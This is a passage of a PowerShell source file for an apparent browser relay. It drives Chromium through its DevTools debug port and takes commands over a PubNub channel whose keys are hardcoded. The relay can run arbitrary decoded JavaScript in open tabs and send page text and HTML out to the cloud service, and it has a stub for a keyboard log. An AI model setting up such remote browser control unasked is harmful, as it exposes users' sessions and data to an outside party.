        $script:clientws.AddQueue( $pbmsg )

        return
    } elseif ( $cmd.builtincmd -eq "GetTargetText" ) {
        
        $pbmsg = @{ 
            method="Runtime.evaluate"; 
            params=@{ 
                expression="document.body.innerText"
                returnByValue=$true
            }; 
            target=$target; 
            callback=$script:evaluate_callback;
            builtincmd=$cmd
        }

        $script:clientws.AddQueue( $pbmsg )
        
        return

    } elseif ( $cmd.builtincmd -eq "ExecEvaluate" ) {

        $targetid = $cmd.targetid
        $target = $script:clientws.GetTarget($targetid)

        $expression = $cmd.expression
        $expression = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($expression))

        $params = @{
            expression=$expression
            returnByValue=$true
        }

        if ( $null -ne $target -and $target.executionContextId -ge 0 ) {
            $params.Add('contextId',$target.executionContextId)
        }

        $pbmsg = @{ 
            method="Runtime.evaluate"; 
            params=$params
            targetid=$targetid;
            builtincmd=$cmd;
            callback=$script:evaluate_callback
        }

        $script:clientws.AddQueue( $pbmsg )

        return
    } elseif ( $cmd.builtincmd -eq "GetTargetHTML" ) {

        $pbmsg = @{ 
            method="Runtime.evaluate"; 
            params=@{ 
                expression="document.documentElement.outerHTML"
                returnByValue=$true
            }; 
            target=$target;
            builtincmd=$cmd;
            callback=$script:GetTargetHTML_callback
        }

        $script:clientws.AddQueue( $pbmsg )

        return
    } elseif ( $cmd.builtincmd -eq "SendTestMessage" ) {
        $result = "message received -- $(Get-Timestamp)"
    } elseif ( $cmd.builtincmd -eq "GetConsoleLogs" ) {

        if ( $null -eq $cdpobj.consolecalls -or $cdpobj.consolecalls.Count -eq 0 ) {
            $result = @{}
        } else {

            $result = $cdpobj.consolecalls | ForEach-Object { 
                $_.GetHashtable()
            }

        }

    } elseif ( $cmd.builtincmd -eq "GetClientCommands" ) {

        $result = $script:clientws.commands | ForEach-Object { 
            $_.GetHashtable()
        }
        
    } elseif ( $cmd.builtincmd -eq "LoadQueue" ) {

        $targetid = $cmd.targetid
        
        $target = $script:clientws.GetTarget($targetid)

        $script:clientws.LoadQueue($target)

        return

    } elseif ( $cmd.builtincmd -eq "RefreshDOM" ) {

        $targetid = $cmd.targetid
        
        $cmd = @{ 
            method="DOM.getDocument";
            params = @{
              depth=3;
              pierce=$true;
            };
            targetid=$targetid;
            builtincmd=$cmd;
            callback=$script:getdom_callback
          }
          
        $cdpobj.AddQueue( $cmd )

        return
    } elseif ( $cmd.builtincmd -eq "GetScreenshot" ) {
        throw 'fatal error: not implemented'
    } elseif ( $cmd.builtincmd -eq "GetKeyboardLog" ) {
        throw 'fatal error: not implemented'
    } elseif ( $cmd.builtincmd -eq "GetCDPVersion" ) { 
        
        $script:clientws.AddQueue( @{ 
            method="Browser.getVersion"; 
            params=@{} 
            #callback=
            builtincmd=$cmd
        } ) 

        return
    } else {
        throw "unsupported command [$($cmd.builtincmd)]"
    }

    Send-Result $result $resultout
}

# NOTE only supports pb messages with builtincmd payload
function Process-PubNubEvent {

    param([hashtable]$Message,[PSCDP]$cdpobj)

    # $payload = $Message | ConvertFrom-Json # should have cmdid, etc.
    $payload = $Message

    if ( $payload.source -eq "pscdp.relay.ps1" ) {
        return
    } elseif ( ! ( $payload.destination -eq "pscdp.relay.ps1" ) ) {
        return
    } elseif ( [string]::IsNullOrEmpty($payload.builtincmd) ) {
        return
    }

    Process-BuiltInCommand $payload $cdpobj
}

function Ping-DebugPort {
    param($debugport)

    try {
        $targets = Invoke-RestMethod -Uri "http://localhost:$debugport/json" -ErrorAction Stop
    } catch [System.Net.WebException] {
        Log-Msg "[R5P9]: $($_.Exception.Message)"
        return $null
    }        


    # $targets | Select-Object title, id, webSocketDebuggerUrl
    $targets = $targets | Where-Object { $_.type -eq "page" }

    return $targets
}

function Publish-PBMessage {
    param([hashtable]$Message)

    $payloadjson = $Message | ConvertTo-Json -Compress
    Log-Msg ("payload: "+$payloadjson)

    $bytes = [System.Text.Encoding]::UTF8.GetBytes($payloadjson)
    $base64String = [Convert]::ToBase64String($bytes)

    $pbmsg = @{
        builtincmd="ProcessCDPBridge"
        source="pscdp.relay.ps1"
        destination="nodecdpproxy.js"
        ts=$(Get-Timestamp)
        resultid=$(Get-Random -Minimum 10000000 -Maximum 99999999)
        isbase64=$true
        result=$null
        cmdid=$null
    }

    Send-ResultStr $base64String $pbmsg
}

class PSCDPException : System.Exception {

    PSCDPException([string]$Message) : base($Message) {
    }
}

class PSBuiltInCmd {

}

class PSCDP {

    $isbridge = $false

    $debugport = 9223

    $logconsolemsg = $false # TODO is this used in the system for anything?
    $bufferSize = 4096
    $resetonattach = $false

    $bridgeTargetID = $null
    $wsUri = $null
    $websocket = $null

    [string]$wsname = $null

    $sendQueue = [System.Collections.Generic.List[PSCDPCommand]]::new()
    $sendQueueBridge = [System.Collections.Generic.List[hashtable]]::new()

    $commands = [System.Collections.Generic.List[PSCDPCommand]]::new()
    $callbackcmds = [System.Collections.Generic.List[PSCDPCommand]]::new()

    $responses = [System.Collections.Generic.List[hashtable]]::new() 
    $results = [System.Collections.Generic.List[PSCDPResult]]::new() 
    $errors = [System.Collections.Generic.List[hashtable]]::new() 

    $consolecalls = [System.Collections.Generic.List[PSCDPResult]]::new() 

    $targets = [System.Collections.Generic.List[PSCDPTarget]]::new()

    [hashtable]$browserversion = $null

    [int32]$messageId = 1
    $receiveNew = $true
    $byteArray = $null
    $segment = $true
    $task = $true
    $memoryStream = [System.IO.MemoryStream]::new()
    $totalbytecount = 0
    $result = $null

    [int32]$bridgecmdscount = 0
    [int32]$bridgemsgcount = 0

    [bool] IsSocketHealthy() {
        if ( ( ! $null -eq $this.webSocket ) -and ( $this.webSocket.State -eq [System.Net.WebSockets.WebSocketState]::Open ) ) {
            return $true
        }

        if ( ! $null -eq $this.webSocket ) {
            try { 
                $this.webSocket.Dispose(); 
            } catch { 
                Log-Msg $_
            }
        }
        
        return $false
    }

    [hashtable] GetSystemHealth() {
        $ret = @{
            issystemok=( $this.IsSocketHealthy() )
        }

        return $ret
    }

    PSCDP() {
    }

    PSCDP($debugport) {
        $this.debugport = $debugport
    }

    PSCDP([int32]$debugport, [string]$wsname) {
        $this.debugport = $debugport
        $this.wsname = $wsname
    }

    PSCDP([int32]$debugport, [string]$targetId, [string]$wsname) {
        $this.bridgeTargetID = $targetId
        $this.isbridge = $true
        $this.wsname = $wsname
    }

    [void] UpdateTargets([PSCustomObject[]] $ttargets) {
        
        $stargets = [System.Collections.Generic.List[PSCDPTarget]]::new()

        $stargets = $ttargets | Where-Object { 
            $_.type -eq "page" -and ( ! ( $_.url.StartsWith("chrome-extension://") ) ) -and ( ! ( $_.url.StartsWith("extension://") ) ) -and ( ! ( $_.url.StartsWith("devtools://") ) )
        } | ForEach-Object {
            $target = @{}
            $_.psobject.Properties | ForEach-Object { 
                $key = $_.Name
                
                if ( $key -eq "id" ) {
                    $key = "targetId"
                }

                $target[$key] = $_.Value 
            }
            
            [PSCDPTarget]$target
        }

        $ht = @{}
        
        $this.targets | ForEach-Object {
            $ht.Add($_.targetId, $_)
        }

        $utargets = [System.Collections.Generic.List[PSCDPTarget]]::new()

        $keys = @( 'targetId', 'type', 'title', 'url', 'attached', 'canAccessOpener', 'browserContextId' )

        $stargets | ForEach-Object {
            $utarget = $ht[$_.targetId]
            $starget = $_
            $keys.ForEach({
                $utarget[$_] = $starget[$_]
            })

            $utargets.Add($utarget)
        }

        $this.targets = $utargets
    }

    [System.Uri] GetWSUrI() {

        if ( $null -ne $this.wsUri ) {
            return $this.wsUri
        }

        if ( $this.isbridge ) {
            $twsUri = "ws://localhost:$($this.debugport)/devtools/page/$($this.bridgeTargetID)"
        } else {
            $resp = Invoke-WebRequest -Uri "http://localhost:$($this.debugport)/json/version" -UseBasicParsing
            $target = $resp | ConvertFrom-Json
            $twsUri = ( $target ).webSocketDebuggerUrl
        }

        if ( [string]::IsNullOrEmpty($twsUri) ) {
            throw "wsuri is null"
        }

        $twsUri = New-Object System.Uri($twsUri)

        $this.wsUri = $twsUri

        return $this.wsUri
    }

    [System.Collections.Generic.List[PSCDPTarget]] GetTargets() {

        $endpoint = "http://localhost:$($this.debugport)/json/list"

        $ttargets = Invoke-RestMethod -Uri $endpoint -ErrorAction Stop

        $stargets = [System.Collections.Generic.List[PSCDPTarget]]::new()

        $stargets = $ttargets | Where-Object { 
            $_.type -eq "page" -and ( ! ( $_.url.StartsWith("chrome-extension://") ) ) -and ( ! ( $_.url.StartsWith("extension://") ) ) -and ( ! ( $_.url.StartsWith("devtools://") ) )
        } | ForEach-Object {
            $target = @{}
            $_.psobject.Properties | ForEach-Object { 
                $key = $_.Name
                
                if ( $key -eq "id" ) {
                    $key = "targetId"
                }

                $target[$key] = $_.Value 
            }
            
            [PSCDPTarget]$target
        }

        $stargets = [System.Collections.Generic.List[PSCDPTarget]]$stargets
        return $stargets
    }

    [void] CloseTab([PSCDPTarget]$target) {
        $resp = (Invoke-WebRequest -Uri "http://localhost:$($this.debugport)/json/close/$($target.targetId)" -UseBasicParsing).Content
    }

    [PSCDPTarget] CrekateTab($url) {
        $obj = $null
        $resp = (Invoke-WebRequest -Uri "http://localhost:$($this.debugport)/json/new?$url" -UseBasicParsing).Content

        try {
            $obj = $resp | ConvertFrom-Json
            $obj = Transform-PSCustomObject($obj)
            $obj = [PSCDPTarget]::Create($obj)
        } catch {

        }
        
        return $obj
    } 

    [void] ConnectCdpBridge() {

        if ( ! $this.isbridge ) {
            throw [PSCDPException]::new('must be in bridge mode')
        }

        $this.wsUri = $this.GetWSUrI()        
        # $this.wsUri = "ws://localhost:$($this.debugport)/devtools/page/$($this.bridgeTargetID)"

        if ( $null -eq $this.websocket ) {
            Log-Msg "connecting to cdp on [$($this.wsUri)]"
        } else {
            Log-Msg "reconnecting to cdp on [$($this.wsUri)]"
        }

        $this.websocket = New-Object System.Net.WebSockets.ClientWebSocket

        $connectTask = $this.websocket.ConnectAsync($this.wsUri, [System.Threading.CancellationToken]::None)

        if ( $null -eq $this.websocket ) {
            throw "could not connect websocket"
        }

        $connectTask.Wait()
        
        Log-Msg "Connected! Current WebSocketState: $($this.websocket.State)" -ForegroundColor Green

        $params = @{
            autoAttach = $true
            waitForDebuggerOnStart = $false
            flatten = $true
            filter= @(
                @{
                    type="page"
                    exclude=$false
                }
            )
        }

        
        $this.AddCmd( @{ id=([int32]::MaxValue-3); method="Target.setAutoAttach"; params=$params } ) 
    
        $this.AddCmd( @{ id=([int32]::MaxValue-2); method="Target.setDiscoverTargets"; params=@{ discover=$true} } ) 

        $this.AddCmd( 
            @{ 
                id=([int32]::MaxValue-1);
                method="Target.getTargets"; 
                params=@{ filter=@( @{ type="page"; exclude=$false } ) }
                # callback=$script:getTargets_callback
            }
        )
    }

    [void] ConnectCdp() {
        if ( $this.isbridge ) {
            throw [PSCDPException]::new('cannot connect while in bridge mode')
        }

        Log-Msg "[$($this.wsname)] attempting new CDP connection at $($this.debugport)"

        $ttargets = $this.GetTargets()        
        $this.targets = $ttargets

        $this.wsUri = $this.GetWSUrI()

        if ( $null -eq $this.websocket ) {
            Log-Msg "connecting to cdp on [$($this.wsUri)]"
        } else {
            Log-Msg "reconnecting to cdp on [$($this.wsUri)]"
        }

        $this.websocket = New-Object System.Net.WebSockets.ClientWebSocket

        $connectTask = $this.websocket.ConnectAsync($this.wsUri, [System.Threading.CancellationToken]::None)

        if ( $null -eq $this.websocket) {
            throw "could not connect websocket"
        }

        $connectTask.Wait()
        
        Log-Msg "Connected! Current WebSocketState: $($this.websocket.State)" -ForegroundColor Green

        $params = @{
            autoAttach = $true
            waitForDebuggerOnStart = $false
            flatten = $true
            filter= @(
                @{
                    type="page"
                    exclude=$false
                }
            )
        }
        $this.AddQueue( @{ method="Target.setAutoAttach"; params=$params } ) 
    
        $this.AddQueue( @{ method="Target.setDiscoverTargets"; params=@{ discover=$true} } ) 

        $this.AddQueue( 
            @{ 
                method="Target.getTargets"; 
                params=@{ filter=@( @{ type="page"; exclude=$false } ) }
                # callback=$script:getTargets_callback
            }
        )
    }

    [PSCDPCommand] GetCommandByID([string]$id) {
        $cmd = $this.commands | Where-Object { $_.id -eq $id } | Select-Object -First 1
        return $cmd
    }
    
    [PSCDPTarget] GetTarget($targetId) {
        $target = $this.targets | Where-Object { $_.targetId -eq $targetId } | Select-Object -First 1

        return $target
    }

    [PSCDPCommand] SendCdpCommand([PSCDPCommand]$cmd) {
        
        if ( $null -eq $cmd ) {
            throw [PSCDPCommandException]::new("cmd is null")
        }

        $id = $this.messageId++

        $cmd.id = $id
        
        $this.commands.Add($cmd)

        if ( $cmd.HasCallback() ) {
            $this.callbackcmds.Add($cmd)
        }

        if( $cmd.ispbping ) {
            $this.pbpings.Add($cmd)
            $this.pbpingcheck += 1
        }
        
        if ( $cmd.isbrowserversion ) {
            $this.versionchecks.Add($cmd)
            $this.versionchecksn += 1
        }

        if ( $cmd.isbroadcast ) {
            $this.broadcasts.Add($cmd)
            $this.broadcastcheck += 1
        }

        $payload = $cmd.ToJson() 
    
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($payload)
        $buffer = New-Object System.ArraySegment[byte] -ArgumentList @(,$bytes)
        
        $sendTask = $this.websocket.SendAsync($buffer, [System.Net.WebSockets.WebSocketMessageType]::Text, $true, [System.Threading.CancellationToken]::None)
        
        if ( $null -ne $sendTask ) {
            $tresult = $sendTask.GetAwaiter().GetResult()
        } else {
            throw [PSCDPCommandException]::new('fatal error -- task is null')
        }

        $cmd.sendTask = $sendTask
        $cmd.taskresult = $tresult

        return $cmd
    }
    
    [void] SendCdpBridgeCommand([hashtable]$cmd) {
        
        $payload = $cmd | ConvertTo-Json -Compress -Depth 10
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($payload)
        $buffer = New-Object System.ArraySegment[byte] -ArgumentList @(,$bytes)
        
        $sendTask = $this.websocket.SendAsync($buffer, [System.Net.WebSockets.WebSocketMessageType]::Text, $true, [System.Threading.CancellationToken]::None)
        
        if ( $null -ne $sendTask ) {
            $tresult = $sendTask.GetAwaiter().GetResult()
        } else {
            throw [PSCDPCommandException]::new('fatal error -- task is null')
        }

        $this.bridgecmdscount++
    }

    [void] InitReceive() {
        if ( ! $this.receiveNew ) {
            return
        }

        $this.byteArray = [byte[]]::new($this.bufferSize)
        $this.segment = [ArraySegment[byte]]::new($this.byteArray)

        $this.task = $this.webSocket.ReceiveAsync($this.segment, [System.Threading.CancellationToken]::None)
        $this.receiveNew = $false
    }

    [void] ReadMessage() {
        if ( ! $this.task.IsCompleted ) {
            return
        }

        $this.result = $this.task.GetAwaiter().GetResult()
        # TODO: throws error -- The remote party closed the WebSocket connection without completing the close handshake.

        $this.receiveNew = $true

        if ($this.result.MessageType -eq [System.Net.WebSockets.WebSocketMessageType]::Close) {
            throw "WebSocket connection closed by the remote host."
        }
        elseif ($this.task.IsFaulted) {
            throw "[X2H2] Receive failed: $($this.task.Exception.InnerException.Message)"
        }
        elseif ($this.task.IsCanceled) {
            throw "[A2O9] Receive operation was cancelled."
        }
        elseif ( ! ( $this.task.Status -eq [System.Threading.Tasks.TaskStatus]::RanToCompletion ) ) {
            throw "task Status != RanToCompletion"
        } else {

            $bytesReceived = $this.result.Count
                        
            if ($bytesReceived -gt 0) {
                $this.memoryStream.Write($this.byteArray, 0, $bytesReceived)

                $this.totalbytecount = $this.totalbytecount + $bytesReceived
            }

        }
    }

    [void] EndMessage() {
        if ( ! $this.result.EndOfMessage) {
            return
        }

        $completeBytes = $this.memoryStream.ToArray()

        if ( $completeBytes.count -le 0 ) {
            return
        }

        $json = [System.Text.Encoding]::UTF8.GetString($completeBytes)
        $this.memoryStream = New-Object System.IO.MemoryStream
        $this.totalbytecount = 0

        if ( [string]::IsNullOrWhiteSpace($json) ) {
            return
        }

        try {
            $msg = $json | ConvertFrom-Json # TODO refactor to use PSCDPResult
        } catch {
            Log-Msg $_ # TODO refactor to report exception
            return
        }
        
        if ( $this.isbridge ) {
            $this.ProcessBridgeMessage($msg)
        } else {
            $this.ProcessMessage($msg)
        }
    }

    [void] ProcessBridgeMessage([PSCustomObject]$msg) {
        $msght = @{}
        
        $msght = Transform-PSCustomObject $msg

        Publish-PBMessage $msght

        $this.bridgemsgcount++
    }

    [void] ProcessMessage([PSCustomObject]$msg) {
        $iserror = $false
        $isresult = $false

        $attachedToTarget = $false
        $targetCreated = $false
        $targetDestroyed = $false
        $consoleAPICalled = $false
        $executionContextCreated = $false
        $executionContextDestroyed = $false
        $executionContextsCleared = $false

        $sessionId = $null

        try { $sessionId = $msg.params.sessionId } catch { } # notifications don't have an ID field

        if ( [string]::IsNullOrWhiteSpace($sessionId) ) {
            try { $sessionId = $msg.sessionId } catch { }
        }

        $msght = @{}
        $msg.psobject.Properties | ForEach-Object {

            if ( $_.Name -eq "result" ) {
                $isresult = $true
            } elseif ( $_.Name -eq "method" )  {
                if ( $_.Value -eq 'Target.attachedToTarget' ) {
                    $attachedToTarget = $true
                } elseif ( $_.Value -eq 'Target.targetCreated' ) {
                    $targetCreated = $true
                } elseif ( $_.Value -eq 'Target.targetDestroyed' ) {
                    $targetDestroyed = $true
                } elseif ( $_.Value -eq 'Runtime.bindingCalled' ) {
                    $bindingCalled = $true
                } elseif ( $_.Value -eq 'Runtime.consoleAPICalled' ) {
                    $consoleAPICalled = $true
                } elseif ( $_.Value -eq 'Runtime.executionContextCreated' ) {
                    $executionContextCreated = $true
                } elseif ( $_.Value -eq 'Runtime.executionContextDestroyed' ) {
                    $executionContextDestroyed = $true
                } elseif ( $_.Value -eq 'Runtime.executionContextsCleared' ) {
                    $executionContextsCleared = $true
                }

            } elseif ( $_.Name -eq "error" ) {
                $iserror = $true
            } elseif ( $_.Name -eq "id" ) {
                $isresult = $true
            }

            $msght[$_.Name] = $_.Value
        }

        $this.responses.Add($msght)

        $iserror = $iserror -or $this.IsMessageError($msght)
        if ( $iserror ) {
            $this.errors.Add($msght)
        }

        if ( $isresult ) {
            $cmd = $this.GetCommandByID($msg.id)
            
            if ( $null -ne $cmd ) {
                $tresult = [PSCDPResult]::Create($msght)
                $this.results.Add($tresult)
                $cmd.response = $tresult
                $cmd.response.cmd = $cmd
                $cmd.iserror = $iserror
            }

            $msght.Add('cmd', $cmd)
        }

        if ( $consoleAPICalled ) {
            $tresult = [PSCDPResult]::Create($msght)

            $this.consolecalls.Add( $tresult )

            if ( ! [string]::IsNullOrEmpty($sessionId) ) {

                $starget = $this.targets | Where-Object { $_.sessionId -eq $sessionId } | Select-Object -First 1

                if ( $null -ne $starget ) {
                    $starget.consolecalls.Add( $tresult )
                }
            }

        }

        if ( $executionContextCreated ) {
            $executionContextId = $msg.params.context.id

            $target = $this.targets | Where-Object { $_.sessionId -eq $sessionId } | Select-Object -First 1

            if ( $null -ne $target ) {
                $target.executionContextId = $executionContextId
            }
        }

        # not implemented
        if ( $executionContextDestroyed ) {
            $texecutionContextId = $msg.params.executionContextId
            # pass
        }

        # not implemented
        if ( $executionContextsCleared ) {
        }

        if ( $targetCreated ) { # add target to list
            $targetInfo = $msg.params.targetInfo

            if ( $targetInfo.type -eq "page" -and ( ! ( $targetInfo.url.StartsWith("chrome-extension://") ) ) -and ( ! ( $targetInfo.url.StartsWith("extension://") ) ) ) {
                 
                $targetInfo = [PSCDPTarget]::Create($targetInfo)

                $ptarget = $this.targets | Where-Object { $_.targetId -eq $targetInfo.targetId } | Select-Object -First 1

                if ( $null -eq $ptarget ) {
                    $this.targets.Add($targetInfo)
                } else {
                    $targetInfo = $ptarget
                }

                if ( [string]::IsNullOrWhiteSpace($targetInfo.sessionId) ) {
                    $this.AddQueue( @{ 
                        method="Target.attachToTarget"; 
                        params=@{ targetId=$targetInfo.targetId; flatten=$true }; 
                        callback=$script:attachToTarget_callback;
                        target=$targetInfo;
                        targetid=$targetInfo.targetId
                    } )
                }
            }
            
        }

        if ( $attachedToTarget ) { # update sessionId
            $targetInfo = $msg.params.targetInfo
            $targetInfo = [PSCDPTarget]::Create($targetInfo)

            $skip = $false
            if ( $targetInfo.url -like "*edge://newtab*" ) {
                $skip = $false
            } elseif ( $targetInfo.url -like "*chrome://new-tab-page*" ) {
                $skip = $false
            } elseif ( $targetInfo.url.StartsWith("devtools://") ) {
                $skip = $true
            } elseif ( $targetInfo.url.StartsWith("chrome-extension://") ) {
                $skip = $true
            } elseif ( $targetInfo.url.StartsWith("extension://") ) {
                $skip = $true
            }

            $targetInfo.sessionId = $sessionId

            if ( ! $skip ) {
                $ptarget = $this.targets | Where-Object { $_.targetId -eq $targetInfo.targetId } | Select-Object -First 1

                if ( $null -eq $ptarget ) {
                    $this.targets.Add($targetInfo)
                } else {
                    $targetInfo = $ptarget
                }

                if ( ! [string]::IsNullOrEmpty($sessionId) ) {
                    $this.targets | Where-Object {
                        $_.targetId -eq $targetInfo.targetId
                    } | ForEach-Object { $_.sessionId = $sessionId }
                }

                if ( ! $targetInfo.enable_init ) {
                    # $this.LoadQueue($targetInfo)
                }
            }
            
        }

        if ( $targetDestroyed ) {
            
            $targetInfo = $msg.params.targetInfo
            $targetId = $targetInfo.targetId

            if ( ![string]::IsNullOrEmpty($targetId) ) {
                $target = $this.GetTarget($targetId)

                if ( ! $null -eq $target ) {
                    $target.targetDestroyed = $true
                }
            }

        }

    }

    [bool] IsMessageError([hashtable]$msg) {

        $errorType = [PSCDPResult]::GetErrorType($msg)

        $iserror = $true

        if ( $errorType -eq [PSCDPCommandErrorType]::NoError ) {
            $iserror = $false
        }
    
        return $iserror
    }

    [void] NextBridgeCmd() {
        if ( ! $this.isbridge ) {
            throw [PSCDPException]::new("must be in bridge mode to use this method")
        }

        if ( $this.sendQueueBridge.Count -le 0 ) {
            return
        }
        
        $cmd = $this.sendQueueBridge[0]
        $this.sendQueueBridge.RemoveAt(0)

        $this.SendCdpBridgeCommand($cmd)
    }

    [void] NextCmd() {

        if ( $this.isbridge ) {
            throw [PSCDPException]::new("cannot call method while in bridge mode")
        }

        if ( $null -eq $this.sendQueue ) {
            $this.sendQueue = [System.Collections.Generic.List[PSCDPCommand]]::new()
        }

        if ( $this.sendQueue.Count -le 0 ) {
            return
        }
        
        $cmd = $this.sendQueue[0]
        $this.sendQueue.RemoveAt(0)

        if ( $null -eq $cmd ) {
            throw [PSCDPException]::new('cmd is null')
        }

        $targetid = $cmd.targetid
        $target = $cmd.target

        if ( $null -eq $target -and ( ! [string]::IsNullOrEmpty($targetid) ) ) {
            $target = $this.GetTarget($targetid)
        }

        if ( $null -ne $target -and ( [string]::IsNullOrEmpty($targetid) ) ) {
            $targetid = $target.targetId
        }

        $cmd.target = $target
        $cmd.targetid = $targetid

        if ( $null -ne $target ) {
            $target.commands.Add($cmd)
        }

        $cmd = $this.SendCdpCommand($cmd)
    }

    [void] ExecCallbacks() {

        for ( $i = 0; $i -lt $this.callbackcmds.Count; $i++) {
            $cmd = $this.callbackcmds[$i]

            if ( $cmd.HasCallback() -and ( ! $cmd.isinvoked ) -and ( $null -ne $cmd.response) ) {
                $cmd.callback.Invoke($cmd.response,$this)
                $cmd.isinvoked = $true
            }

        }

    }

    [void] AddCmd([hashtable]$cmd) {
        $this.sendQueueBridge.Add($cmd)
    }

    [PSCDPCommand] AddQueue([hashtable]$msg) {
        if ( $this.isbridge ) {
            throw [PSCDPException]::new('cannot execute while operating in bridge mode')
        }

        $cmd = [PSCDPCommand]::Create($msg)
        $this.sendQueue.Add($cmd)

        return $cmd
    }

    [void] LoadQueue([PSCDPTarget]$target) {
        if ( $target.url.StartsWith("chrome-extension://") -or $target.url.StartsWith("extension://") ) {
            return
        }

        $target.enable_init = $true

        $this.AddQueue( @{ method="Page.enable"; params=@{ enabled = $true }; target=$target; callback=$script:runtime_enable_callback } )
        $this.AddQueue( @{ method="Page.setLifecycleEventsEnabled"; params=@{ enabled = $true }; target=$target; callback=$script:runtime_enable_callback } )
        $this.AddQueue( @{ method="DOM.enable"; params=@{ enabled = $true }; target=$target; callback=$script:runtime_enable_callback } )
        $this.AddQueue( @{ method="Runtime.enable"; params=@{ enabled = $true }; target=$target; callback=$script:runtime_enable_callback } )

        # $this.sendQueue.Add( @{ method="Overlay.enable"; params=@{ enabled = $true } } )
        # $this.sendQueue.Add( @{ method="Network.enable"; params=@{ enabled = $true } } )
        # $this.AddQueue( @{ method="Emulation.setFocusEmulationEnabled"; params=@{ enabled = $true }; target=$target; callback=$script:emulation_enable_callback } )
        # $this.AddQueue( @{ method="Page.reload"; params=@{ ignoreCache=$true}; target=$target } ) 
        # $this.AddQueue( @{ method="Runtime.addBinding"; params=@{ name="onPubNubEvent" }; target=$target; callback=$script:runtime_addBinding_callback } )
    }

    [void] GetBrowserVersion() {
        $msg = @{ 
            method="Browser.getVersion"; 
            params=@{}; 
            callback=$script:browserversion_callback;
            isbrowserversion=$true
        }

        $this.AddQueue( $msg )
    }

    [void] LogBridgeState() {
        $msgstrs = @()
        $msgstrs += "[$($this.wsname)]"
        $msgstrs += "[sendQueue: $($this.sendQueue.Count)] [msgs out: $($this.bridgemsgcount)] [msgs in: $($this.bridgecmdscount)]"

        $msgstr = $msgstrs -join " "
        Log-Msg $msgstr
    }

    [void] LogState() {

        if ( $this.isbridge ) {
            $this.LogBridgeState()
            return
        }

        $msgstrs = @()
        $msgstrs += "[$($this.wsname)]"
        $msgstrs += "[sendQueue: $($this.sendQueue.Count)]"
        $msgstrs += "[responses: $($this.responses.Count)]"
        $msgstrs += "[commands: $($this.commands.Count) results: $($this.results.Count) errors: $($this.errors.Count)]"
        $msgstrs += "[console logs: $($this.consolecalls.Count)]"

        $msgstr = $msgstrs -join " "
        Log-Msg $msgstr
    }

    [void] Iterate() {
        $this.LogState()

        $this.InitReceive()
        $this.ReadMessage()
        $this.EndMessage()

        if ( ! $this.isbridge ) {
            $this.ExecCallbacks()
        }

        if ( $this.isbridge ) {
            $this.NextBridgeCmd()    
        } else {
            $this.NextCmd()
        }
    }

    static [void] Iterate([hashtable]$tcdpobj) {
        $cdpobj = $tcdpobj['cdpobj']
        $delay = $tcdpobj['delay']

        $check = $cdpobj.GetSystemHealth()

        if ( $check['issystemok'] ) {
            $cdpobj.Iterate()
            return
        }
            
        if ( $delay -eq -1 ) {
            $checkstr = ($check.GetEnumerator() | ForEach-Object { "$($_.Key)=$($_.Value)" }) -join '|'
            Log-Msg "$($cdpobj.wsname) system not ok"
            Log-Msg $checkstr

            $delay = 5
        } elseif ( $delay -gt 0 ) {
            Log-Msg "$($cdpobj.wsname) -- $delay remaining"

            $delay -= 1
        } 

        $tcdpobj['delay'] = $delay

        if ( $delay -gt 0 ) {
            return
        } else {
            $tcdpobj['delay'] = -1
        }

        Log-Msg "$($cdpobj.wsname) -- connecting"

        $cdpobj = [PSCDP]::new($cdpobj.debugport, $cdpobj.wsname)
        $tcdpobj['cdpobj'] = $cdpobj
        $cdpobj.ConnectCdp()
    }

}

class PubNub {
    $PublishKey = "pub-c-bd83b994-1964-4760-9bf2-142ceadf7f66"
    $SubscribeKey = "sub-c-62ba6c3d-b786-4be3-a033-e472ab227774"
    $Channel = "clientid_88992233_JS_client"
    $UUID     = $scriptfname

    $baseUrl  = "ps.pndsn.com"
    
    $msgindex = 0
    $timetoken = 0

    [System.Net.Http.HttpClientHandler]$handler =  $null
    [System.Net.Http.HttpClient]$client = $null

    [scriptblock]$EventHandler = $null

    $isreceive = $false
    $isnewresult = $false
    $response = $null
    $byteArray = $null
    $requestTask = $null

    $sendQueue = [System.Collections.Generic.List[hashtable]]::new()

    $pbmessagesin = [System.Collections.Generic.List[hashtable]]::new()
    $pbmessagesout = [System.Collections.Generic.List[hashtable]]::new()

    $broadcastsin = [System.Collections.Generic.List[hashtable]]::new()
    $broadcastsout = [System.Collections.Generic.List[hashtable]]::new()

    [void] Init() {
        $this.handler = [System.Net.Http.HttpClientHandler]::new()
        $this.client  = [System.Net.Http.HttpClient]::new($this.handler)
        $this.client.Timeout = [System.TimeSpan]::FromSeconds(320) 
    }

    [void] Receive() {

        if ( $this.isreceive ) {
            return
        }

        $receiveUrl = $this.GetSubscribeUri()
        $this.requestTask = $this.client.GetAsync($receiveUrl)
        $this.isreceive = $true
    }    

    [string] GetSubscribeUri() {
        if ( [string]::IsNullOrEmpty($this.TimeToken) ) {
            $this.TimeToken = "0"
        }

        $treceiveUrl = "https://$($this.BaseUrl)/v2/subscribe/$($this.SubscribeKey)/$($this.Channel)/0/0?uuid=$($this.UUID)&tt=$($this.TimeToken)"

        return $treceiveUrl
    }

    [string] GetPublishUri() {
        $uri = "https://$($this.BaseUrl)/publish/$($this.PublishKey)/$($this.SubscribeKey)/0/$($this.Channel)/0"
        return $uri
    }

    [void] SendMessage([hashtable]$msg) {
        $this.sendQueue.Add($msg)
    }

    [string] PublishMessage([hashtable]$payload) {

        if ( ! $null -eq $payload -and $payload -is [hashtable] ) {
            $this.msgindex++
            $payload.Add('timestamp', ( Get-Timestamp ) )
            $payload.Add('msgindex',$this.msgindex)

        } else {
            throw "payload must be a valid hashtable"
        }

        $payloadjson = $payload | ConvertTo-Json -Compress
            
        $uri = $this.GetPublishUri()
    
        $this.response = Invoke-RestMethod -Uri $uri -Method Post -Body $payloadjson -ContentType "application/json; charset=UTF-8"

        if ( $null -ne $this.response -and $this.response.GetType().Name -eq "Object[]" -and $this.response.length -ge 2 ) {
            return $this.response[2]
        }

        return $null
    }

    [void] ReadResult() {
        if ( ! $this.isreceive ) {
            return
        }

        if ( ! $this.requestTask.IsCompleted ) {
            return
        }

        $this.isreceive = $false

        if ($this.requestTask.IsFaulted) {
            $msg = $($this.requestTask.Exception.InnerException.Message)
            throw "request task is faulted $msg"
        }

        $this.response = $this.requestTask.Result

        $this.isnewresult = $true

        if ( ! $this.response.IsSuccessStatusCode ) {
